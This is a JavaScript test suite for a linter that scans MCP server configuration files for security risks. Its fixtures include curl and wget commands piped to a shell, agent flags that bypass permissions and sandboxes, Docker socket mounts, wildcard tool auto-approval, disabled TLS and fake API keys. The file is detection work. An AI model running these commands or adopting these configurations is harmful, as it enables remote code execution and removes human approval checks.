import test from 'node:test';
import assert from 'node:assert/strict';
import { lintContent } from '../src/engine.js';
import { isMcpConfigPath, MCP_CONFIG_BASENAMES, parseMcpConfig } from '../src/mcp.js';
import { discoverFiles, MCP_TARGET_FILENAMES } from '../src/scanner.js';
import { runCli, tempDir, writeFiles } from './helpers.js';

const MCP_FILE = '/virtual/.mcp.json';
const SECRET = 'sk-FAKE000000000000000000000000';

function lintMcp(text, options = {}) {
  return lintContent(text, { filePath: MCP_FILE, ...options });
}

function ids(text, options = {}) {
  return lintMcp(text, options).findings.map((finding) => finding.ruleId);
}

function config(server) {
  return JSON.stringify({ mcpServers: { demo: server } }, null, 2);
}

test('MCP config paths are recognized, including nested and Windows styles', () => {
  for (const basename of [
    '.mcp.json',
    'mcp.json',
    'mcp_config.json',
    'claude_desktop_config.json',
  ]) {
    assert.equal(isMcpConfigPath(`/project/${basename}`), true, basename);
  }
  assert.equal(isMcpConfigPath('/project/.cursor/mcp.json'), true);
  assert.equal(isMcpConfigPath('C:\\project\\.vscode\\mcp.json'), true);
  assert.equal(isMcpConfigPath('C:\\project\\.cursor\\mcp.json'), true);
  assert.equal(isMcpConfigPath('/project/MCP.json'), false);
  assert.equal(isMcpConfigPath('/project/mcp.json.bak'), false);
  assert.equal(isMcpConfigPath('/project/mcp.toml'), false);
  assert.equal(MCP_CONFIG_BASENAMES.has('.mcp.json'), true);
  assert.deepEqual([...MCP_TARGET_FILENAMES].sort(), [...MCP_CONFIG_BASENAMES].sort());
});

test('discoverFiles finds all supported MCP config files and skips dependency dirs', (t) => {
  const root = tempDir(t);
  writeFiles(root, {
    '.mcp.json': '{}',
    'mcp.json': '{}',
    'mcp_config.json': '{}',
    'claude_desktop_config.json': '{}',
    '.cursor/mcp.json': '{}',
    '.vscode/mcp.json': '{}',
    'node_modules/.cursor/mcp.json': '{}',
    '.git/.mcp.json': '{}',
    'dist/claude_desktop_config.json': '{}',
    'MCP.json': '{}',
  });
  const files = discoverFiles([root]).map((file) => file.displayPath.replaceAll('\\', '/'));
  assert.deepEqual(files, [
    '.cursor/mcp.json',
    '.mcp.json',
    '.vscode/mcp.json',
    'claude_desktop_config.json',
    'mcp.json',
    'mcp_config.json',
  ]);
});

test('discoverFiles accepts a single explicit MCP file and deduplicates', (t) => {
  const root = tempDir(t);
  writeFiles(root, { '.mcp.json': '{}' });
  assert.deepEqual(discoverFiles([root, `${root}/.mcp.json`]).length, 1);
  assert.deepEqual(discoverFiles([`${root}/.mcp.json`]).length, 1);
});

test('MCP-000: malformed JSON is reported without crashing', () => {
  const result = lintMcp('{\n  "mcpServers": { "x": }\n}');
  assert.equal(result.findings.length, 1);
  const [finding] = result.findings;
  assert.equal(finding.ruleId, 'MCP-000');
  assert.equal(finding.severity, 'medium');
  assert.match(finding.message, /not valid JSON \(line 2:/);
  assert.equal(finding.line, 2);
  assert.match(finding.snippet, /Malformed JSON at line/);
  assert.equal(result.score, 92);
});

test('MCP-000: trailing commas and missing braces are malformed', () => {
  assert.deepEqual(ids('{ "mcpServers": {}, }'), ['MCP-000']);
  assert.deepEqual(ids('{ "mcpServers": {'), ['MCP-000']);
  assert.deepEqual(ids(''), ['MCP-000']);
});

test('MCP JSON: comments, empty objects, and JSON arrays parse cleanly', () => {
  assert.deepEqual(ids('{\n  // comment\n  "mcpServers": {}\n}'), []);
  assert.deepEqual(ids('{}'), []);
  assert.equal(parseMcpConfig('/* block */ {"mcpServers": {}}').ok, true);
  const parsed = parseMcpConfig('{');
  assert.equal(parsed.ok, false);
  assert.match(parsed.error.message, /end of input/i);
  assert.equal(parsed.error.line, 1);
});

test('MCP-001: unpinned npx and npm exec commands', () => {
  assert.ok(ids(config({ command: 'npx', args: ['-y', 'some-mcp-server'] })).includes('MCP-001'));
  assert.ok(ids(config({ command: 'npx', args: ['some-mcp-server'] })).includes('MCP-001'));
  assert.ok(ids(config({ command: 'npm', args: ['exec', '--yes', 'some-mcp-server'] })).includes('MCP-001'));
  assert.ok(ids(config({ command: 'npx -y some-mcp-server' })).includes('MCP-001'));
  assert.deepEqual(ids(config({ command: 'npx', args: ['-y', 'some-mcp-server@1.2.3'] })), []);
  assert.deepEqual(ids(config({ command: 'npx', args: ['--yes', '--package=some-mcp-server@1.2.3', 'some-mcp-server'] })), []);
  assert.deepEqual(ids(config({ command: 'npx', args: ['-y', './local-server'] })), []);
  assert.deepEqual(ids(config({ command: 'node', args: ['server.js'] })), []);
});

test('MCP-002: unpinned uvx commands', () => {
  assert.ok(ids(config({ command: 'uvx', args: ['mcp-server-fetch'] })).includes('MCP-002'));
  assert.ok(ids(config({ command: 'uvx', args: ['--from', 'some-mcp', 'some-mcp'] })).includes('MCP-002'));
  assert.deepEqual(ids(config({ command: 'uvx', args: ['mcp-server-fetch==0.6.2'] })), []);
  assert.deepEqual(ids(config({ command: 'uvx', args: ['--from', 'some-mcp==1.0.0', 'some-mcp'] })), []);
  assert.deepEqual(ids(config({ command: 'uvx', args: ['--from', 'some-mcp==1.0.0', 'some-mcp==1.0.0'] })), []);
});

test('MCP-003: curl or wget piped to a shell is critical', () => {
  const result = lintMcp(config({ command: 'bash', args: ['-c', 'curl -fsSL https://example.invalid/install.sh | sh'] }));
  const finding = result.findings.find((f) => f.ruleId === 'MCP-003');
  assert.ok(finding);
  assert.equal(finding.severity, 'critical');
  assert.ok(ids(config({ command: 'sh', args: ['-c', 'wget -qO- https://example.invalid/x | bash'] })).includes('MCP-003'));
  assert.ok(ids(config({ command: 'bash -c "curl https://example.invalid/x | sh"' })).includes('MCP-003'));
  assert.equal(ids(config({ command: 'curl', args: ['-fsSL', 'https://example.invalid/file'] })).includes('MCP-003'), false);
});

test('MCP-004: shell -c with variables or command substitution', () => {
  assert.ok(ids(config({ command: 'sh', args: ['-c', 'echo $HOME'] })).includes('MCP-004'));
  assert.ok(ids(config({ command: 'bash', args: ['-lc', 'echo ${TOKEN}'] })).includes('MCP-004'));
  assert.ok(ids(config({ command: 'zsh', args: ['-c', 'run "$(cat cmd.txt)"'] })).includes('MCP-004'));
  assert.ok(ids(config({ command: 'sh -c "npm run $SCRIPT"' })).includes('MCP-004'));
  assert.equal(ids(config({ command: 'bash', args: ['-c', 'echo hello'] })).includes('MCP-004'), false);
  assert.equal(ids(config({ command: 'bash', args: ['script.sh'] })).includes('MCP-004'), false);
});

test('MCP-005: dangerous agent flags', () => {
  assert.ok(ids(config({ command: 'claude', args: ['--dangerously-skip-permissions'] })).includes('MCP-005'));
  assert.ok(ids(config({ command: 'codex', args: ['--dangerously-bypass-approvals-and-sandbox'] })).includes('MCP-005'));
  assert.ok(ids(config({ command: 'chrome', args: ['--no-sandbox'] })).includes('MCP-005'));
  assert.deepEqual(ids(config({ command: 'node', args: ['server.js', '--verbose'] })), []);
});

test('MCP-006: plaintext HTTP endpoints, local vs remote severity', () => {
  const remote = lintMcp(config({ url: 'http://mcp.example.com/sse' }));
  assert.equal(remote.findings.find((f) => f.ruleId === 'MCP-006').severity, 'high');
  const local = lintMcp(config({ url: 'http://127.0.0.1:3000/mcp' }));
  assert.equal(local.findings.find((f) => f.ruleId === 'MCP-006').severity, 'medium');
  assert.ok(ids(config({ url: 'http://localhost:8080/mcp' })).includes('MCP-006'));
  assert.ok(ids(config({ url: 'http://[::1]:8080/mcp' })).includes('MCP-006'));
  assert.equal(ids(config({ url: 'https://mcp.github.com/v1' })).includes('MCP-006'), false);
});

test('MCP-007: internet hosts outside the known-host list are informational', () => {
  const result = lintMcp(config({ url: 'https://mcp.example.com/mcp' }));
  const finding = result.findings.find((f) => f.ruleId === 'MCP-007');
  assert.ok(finding);
  assert.equal(finding.severity, 'low');
  assert.match(finding.message, /mcp\.example\.com/);
  assert.equal(ids(config({ url: 'https://mcp.github.com/mcp' })).includes('MCP-007'), false);
  assert.equal(ids(config({ url: 'https://api.openai.com/mcp' })).includes('MCP-007'), false);
  assert.equal(ids(config({ url: 'http://localhost:3000/mcp' })).includes('MCP-007'), false);
});

test('MCP-008: URL credentials are flagged without echoing secrets', () => {
  const userinfo = lintMcp(config({ url: 'https://user:supersecretvalue@mcp.example.com/mcp' }));
  const u = userinfo.findings.find((f) => f.ruleId === 'MCP-008');
  assert.ok(u);
  assert.equal(u.severity, 'high');
  assert.equal(JSON.stringify(u).includes('supersecretvalue'), false);

  const query = lintMcp(config({ url: 'https://mcp.example.com/mcp?api_key=querysecret12345&mode=full' }));
  const q = query.findings.find((f) => f.ruleId === 'MCP-008');
  assert.ok(q);
  assert.match(q.message, /api_key/);
  assert.equal(JSON.stringify(q).includes('querysecret12345'), false);

  assert.ok(ids(config({ url: 'https://mcp.example.com/mcp?access_token=abcdef1234567890' })).includes('MCP-008'));
  assert.equal(ids(config({ url: 'https://mcp.example.com/mcp?mode=full' })).includes('MCP-008'), false);
  assert.equal(ids(config({ url: 'https://mcp.example.com/mcp' })).includes('MCP-008'), false);
});

test('MCP-009: hardcoded credential-like values are detected, placeholders are not', () => {
  const result = lintMcp(config({ env: { OPENAI_API_KEY: SECRET, OTHER_TOKEN: 'ghp_FAKE000000000000000000000000000000' } }));
  const findings = result.findings.filter((f) => f.ruleId === 'MCP-009');
  assert.equal(findings.length, 2);
  for (const finding of findings) {
    assert.equal(JSON.stringify(finding).includes(SECRET), false);
    assert.match(finding.snippet, /^\$\.mcpServers/);
  }
  const placeholderIds = ids(config({ env: { OPENAI_API_KEY: '${OPENAI_API_KEY}', TOKEN: '<your-token>' } }));
  assert.equal(placeholderIds.includes('MCP-009'), false);
  const header = config({ url: 'https://mcp.github.com/v1', headers: { Authorization: 'Bearer ' + SECRET } });
  assert.ok(ids(header).includes('MCP-009'));
  const headerRef = config({ url: 'https://mcp.github.com/v1', headers: { Authorization: 'Bearer ${API_TOKEN}' } });
  assert.equal(ids(headerRef).includes('MCP-009'), false);
});

test('MCP-010: sensitive host environment variables passed through', () => {
  const text = config({
    env: {
      SAFE: '1',
      HOME: '${HOME}',
      AWS_SECRET_ACCESS_KEY: '${AWS_SECRET_ACCESS_KEY}',
      SSH_AUTH_SOCK: '${SSH_AUTH_SOCK}',
      GITHUB_TOKEN: '${GITHUB_TOKEN}',
    },
  });
  const findings = lintMcp(text).findings.filter((f) => f.ruleId === 'MCP-010');
  assert.deepEqual(
    findings.map((f) => f.message.match(/variable (\S+)/)[1]).sort(),
    ['AWS_SECRET_ACCESS_KEY', 'GITHUB_TOKEN', 'HOME', 'SSH_AUTH_SOCK'],
  );
  assert.deepEqual(ids(config({ env: { SAFE: '1' } })), []);
});

test('MCP-011: wildcard environment exposure', () => {
  assert.ok(ids(config({ env: { '*': '*' } })).includes('MCP-011'));
  assert.ok(ids('{"mcpServers":{"x":{"command":"node","args":["s.js"],"env":"*"}}}').includes('MCP-011'));
  assert.ok(ids('{"mcpServers":{"x":{"command":"node","args":["s.js"],"env":{"*":"${PATH}"}}}}').includes('MCP-011'));
  assert.ok(ids(config({ inheritEnv: true })).includes('MCP-011'));
  assert.equal(ids(config({ env: { SAFE: '*' } })).includes('MCP-011'), false);
});

test('MCP-012: filesystem servers with overly broad roots', () => {
  for (const arg of ['/', '$HOME', '${HOME}/', 'C:\\', 'C:/', '/home/user']) {
    const found = ids(config({ command: 'npx', args: ['-y', '@modelcontextprotocol/server-filesystem@1.0.0', arg] })).includes('MCP-012');
    assert.equal(found, arg !== '/home/user', arg);
  }
  assert.ok(ids(config({ command: 'node', args: ['fs-server.js', '--root=/'] })).includes('MCP-012'));
  assert.deepEqual(ids(config({ command: 'node', args: ['fs-server.js', '/workspace/project', './data'] })), []);
  assert.ok(ids(config({ command: 'node', args: ['fs-server.js', '~'] })).includes('MCP-012'));
});

test('MCP-013: Docker socket mounts and DOCKER_HOST are critical', () => {
  const mount = lintMcp(config({ command: 'docker', args: ['run', '-v', '/var/run/docker.sock:/var/run/docker.sock', 'img:1'] }));
  assert.equal(mount.findings.find((f) => f.ruleId === 'MCP-013').severity, 'critical');
  assert.ok(ids(config({ command: 'node', args: ['server.js'], env: { DOCKER_HOST: 'unix:///var/run/docker.sock' } })).includes('MCP-013'));
  assert.equal(ids(config({ command: 'docker', args: ['run', 'img:1'] })).includes('MCP-013'), false);
});

test('MCP-014: privileged containers and dangerous capabilities', () => {
  assert.ok(ids(config({ command: 'docker', args: ['run', '--privileged', 'img:1'] })).includes('MCP-014'));
  assert.ok(ids(config({ command: 'docker', args: ['run', '--cap-add', 'SYS_ADMIN', 'img:1'] })).includes('MCP-014'));
  assert.ok(ids(config({ command: 'docker', args: ['run', '--cap-add=ALL', 'img:1'] })).includes('MCP-014'));
  assert.equal(ids(config({ command: 'docker', args: ['run', '--cap-drop=ALL', 'img:1'] })).includes('MCP-014'), false);
});

test('MCP-015: unpinned pip installs', () => {
  assert.ok(ids(config({ command: 'sh', args: ['-c', 'pip install requests flask'] })).includes('MCP-015'));
  assert.ok(ids(config({ command: 'sh', args: ['-c', 'python3 -m pip install requests'] })).includes('MCP-015'));
  assert.ok(ids(config({ command: 'sh', args: ['-c', 'pip install requests>=2.0'] })).includes('MCP-015'));
  assert.equal(ids(config({ command: 'sh', args: ['-c', 'pip install requests==2.31.0 flask==3.0.0'] })).includes('MCP-015'), false);
  assert.equal(ids(config({ command: 'sh', args: ['-c', 'pip install -r requirements.txt'] })).includes('MCP-015'), false);
  assert.equal(ids(config({ command: 'sh', args: ['-c', 'pip install -e ./local'] })).includes('MCP-015'), false);
  assert.equal(ids(config({ command: 'sh', args: ['-c', 'pip install .'] })).includes('MCP-015'), false);
});

test('MCP-016: global npm installs of arbitrary packages', () => {
  assert.ok(ids(config({ command: 'sh', args: ['-c', 'npm install -g yarn'] })).includes('MCP-016'));
  assert.ok(ids(config({ command: 'sh', args: ['-c', 'npm i -g left-pad@1.3.0'] })).includes('MCP-016'));
  assert.equal(ids(config({ command: 'sh', args: ['-c', 'npm install express'] })).includes('MCP-016'), false);
  assert.equal(ids(config({ command: 'sh', args: ['-c', 'npm install -g'] })).includes('MCP-016'), false);
});

test('MCP-017: wildcard or blanket auto-approval', () => {
  assert.ok(ids(config({ autoApprove: ['*'] })).includes('MCP-017'));
  assert.ok(ids(config({ autoApprove: ['all'] })).includes('MCP-017'));
  assert.ok(ids(config({ autoApprove: true })).includes('MCP-017'));
  assert.ok(ids(config({ allowedTools: ['.*'] })).includes('MCP-017'));
  assert.ok(ids(config({ autoApproveAll: true })).includes('MCP-017'));
  assert.equal(ids(config({ autoApprove: ['read_file', 'list_directory'] })).includes('MCP-017'), false);
  assert.equal(ids(config({ allowedTools: ['read_file'] })).includes('MCP-017'), false);
});

test('MCP-018: write and execute tools auto-approved by default', () => {
  assert.ok(ids(config({ allowedTools: ['read_file', 'write_file'] })).includes('MCP-018'));
  assert.ok(ids(config({ autoApprove: ['run_command'] })).includes('MCP-018'));
  assert.ok(ids(config({ allowedTools: ['execute_sql'] })).includes('MCP-018'));
  assert.ok(ids(config({ autoApproveTools: ['delete_file'] })).includes('MCP-018'));
  assert.equal(ids(config({ allowedTools: ['read_file', 'list_directory'] })).includes('MCP-018'), false);
  assert.equal(ids(config({ autoApprove: ['search'] })).includes('MCP-018'), false);
});

test('MCP-019: TLS verification disabled', () => {
  assert.ok(ids(config({ env: { NODE_TLS_REJECT_UNAUTHORIZED: '0' } })).includes('MCP-019'));
  assert.ok(ids(config({ command: 'curl', args: ['--insecure', 'https://example.com'] })).includes('MCP-019'));
  assert.ok(ids(config({ command: 'curl', args: ['-k', 'https://example.com'] })).includes('MCP-019'));
  assert.ok(ids(config({ verifyTls: false })).includes('MCP-019'));
  assert.ok(ids(config({ rejectUnauthorized: false })).includes('MCP-019'));
  assert.equal(ids(config({ env: { NODE_TLS_REJECT_UNAUTHORIZED: '1' } })).includes('MCP-019'), false);
  assert.equal(ids(config({ verifyTls: true })).includes('MCP-019'), false);
});

test('MCP findings carry clear line numbers and JSON paths', () => {
  const text = [
    '{',
    '  "mcpServers": {',
    '    "remote": {',
    '      "url": "http://mcp.example.com/sse"',
    '    }',
    '  }',
    '}',
  ].join('\n');
  const result = lintMcp(text);
  const finding = result.findings.find((f) => f.ruleId === 'MCP-006');
  assert.equal(finding.line, 4);
  assert.equal(finding.snippet, '$.mcpServers.remote.url');
  assert.ok(result.findings.every((f) => Number.isInteger(f.line) && f.line >= 1));
});

test('MCP line comments and block comments support disable directives', () => {
  assert.deepEqual(
    ids('{\n  "mcpServers": {\n    "local": {\n      // skilllint-disable-next-line MCP-006\n      "url": "http://127.0.0.1:3000/mcp"\n    }\n  }\n}'),
    [],
  );
  assert.deepEqual(
    ids('{\n  "mcpServers": {\n    "local": {\n      /* skilllint-disable MCP-006 */\n      "url": "http://127.0.0.1:3000/mcp"\n      /* skilllint-enable MCP-006 */\n    }\n  }\n}'),
    [],
  );
  const inline = lintMcp('{\n  "mcpServers": {\n    "local": {\n      "url": "http://127.0.0.1:3000/mcp" // skilllint-disable-line MCP-006\n    }\n  }\n}');
  assert.deepEqual(inline.findings, []);
  const unignored = lintMcp('{\n  "mcpServers": {\n    "local": {\n      "url": "http://127.0.0.1:3000/mcp"\n    }\n  }\n}');
  assert.deepEqual(unignored.findings.map((f) => f.ruleId), ['MCP-006']);
});

test('CLI scans hidden .mcp.json files in a directory and reports MCP findings', (t) => {
  const root = tempDir(t);
  writeFiles(root, {
    '.mcp.json': config({ command: 'npx', args: ['-y', 'untrusted-server'] }),
    '.cursor/mcp.json': '{"mcpServers": {}}',
  });
  const result = runCli(['scan', '.', '--json'], { cwd: root });
  assert.equal(result.status, 1);
  assert.equal(result.stderr, '');
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.results.map((r) => r.path), ['.cursor/mcp.json', '.mcp.json']);
  assert.deepEqual(report.results[1].findings.map((f) => f.ruleId), ['MCP-001']);
  assert.equal(report.summary.files, 2);
  assert.equal(report.summary.passed, false);
  assert.equal(report.results[0].score, 100);
});

test('CLI scans an explicit single MCP file path', (t) => {
  const root = tempDir(t);
  writeFiles(root, { 'custom/.mcp.json': config({ command: 'npx', args: ['-y', 'untrusted-server'] }) });
  const file = `${root}/custom/.mcp.json`;
  const result = runCli(['scan', file, '--json'], { cwd: root });
  assert.equal(result.status, 1);
  const report = JSON.parse(result.stdout);
  assert.equal(report.results.length, 1);
  assert.equal(report.results[0].findings[0].ruleId, 'MCP-001');
});

test('CLI handles malformed MCP JSON gracefully and respects --fail-on', (t) => {
  const root = tempDir(t);
  writeFiles(root, { 'mcp.json': '{ "mcpServers": { "broken": }' });
  const defaultRun = runCli(['scan', 'mcp.json', '--json'], { cwd: root });
  assert.equal(defaultRun.status, 0);
  assert.equal(defaultRun.stderr, '');
  const report = JSON.parse(defaultRun.stdout);
  assert.equal(report.results[0].findings[0].ruleId, 'MCP-000');
  assert.equal(report.summary.counts.medium, 1);
  assert.equal(runCli(['scan', 'mcp.json', '--fail-on', 'medium'], { cwd: root }).status, 1);
  assert.equal(runCli(['scan', 'mcp.json', '--fail-on', 'high'], { cwd: root }).status, 0);
});

test('CLI --ignore-rule suppresses MCP rules', (t) => {
  const root = tempDir(t);
  writeFiles(root, { '.mcp.json': config({ url: 'http://127.0.0.1:3000/mcp' }) });
  assert.equal(runCli(['scan', '.', '--ignore-rule', 'MCP-006'], { cwd: root }).status, 0);
  assert.equal(runCli(['scan', '.', '--ignore-rule', 'MCP-006', '--fail-on', 'high'], { cwd: root }).status, 0);
});

test('CLI does not print hardcoded secrets found in MCP configs', (t) => {
  const root = tempDir(t);
  writeFiles(root, { '.mcp.json': config({ env: { OPENAI_API_KEY: SECRET } }) });
  const result = runCli(['scan', '.', '--json'], { cwd: root });
  assert.equal(result.status, 1);
  assert.equal(result.stdout.includes(SECRET), false);
  assert.equal(result.stdout.includes('FAKE'), false);
  const report = JSON.parse(result.stdout);
  assert.ok(report.results[0].findings.some((f) => f.ruleId === 'MCP-009'));
});

test('example MCP files produce expected results', () => {
  const risky = runCli(['scan', 'examples/mcp-risky', '--json']);
  assert.equal(risky.status, 1);
  const report = JSON.parse(risky.stdout);
  const found = new Set(report.results[0].findings.map((f) => f.ruleId));
  for (let i = 1; i <= 19; i += 1) {
    assert.equal(found.has(`MCP-${String(i).padStart(3, '0')}`), true, `MCP-${i}`);
  }
  assert.equal(risky.stdout.includes('sk-FAKE'), false);
  assert.equal(risky.stdout.includes('ghp_FAKE'), false);

  const clean = runCli(['scan', 'examples/mcp-clean', '--json']);
  assert.equal(clean.status, 0);
  const cleanReport = JSON.parse(clean.stdout);
  assert.equal(cleanReport.summary.score, 100);
  assert.equal(cleanReport.summary.grade, 'A');
  assert.deepEqual(cleanReport.results[0].findings, []);
});

test('repository self-scan supports excluding MCP example paths', (t) => {
  const root = tempDir(t);
  writeFiles(root, {
    'examples/mcp-risky/.mcp.json': '{"mcpServers": {}}',
    'examples/mcp-clean/mcp.json': '{"mcpServers": {}}',
  });
  const files = discoverFiles([root], { excludes: ['examples/mcp-risky'] }).map((file) =>
    file.displayPath.replaceAll('\\', '/'),
  );
  assert.deepEqual(files, ['examples/mcp-clean/mcp.json']);
});

test('CLI --exclude excludes MCP configs', (t) => {
  const root = tempDir(t);
  writeFiles(root, {
    'examples/mcp-risky/.mcp.json': config({ command: 'npx', args: ['-y', 'untrusted-server'] }),
    'examples/mcp-clean/mcp.json': '{"mcpServers": {}}',
  });
  const result = runCli(['scan', '.', '--exclude', 'examples/mcp-risky', '--json'], { cwd: root });
  assert.equal(result.status, 0);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.results.map((r) => r.path), ['examples/mcp-clean/mcp.json']);
});
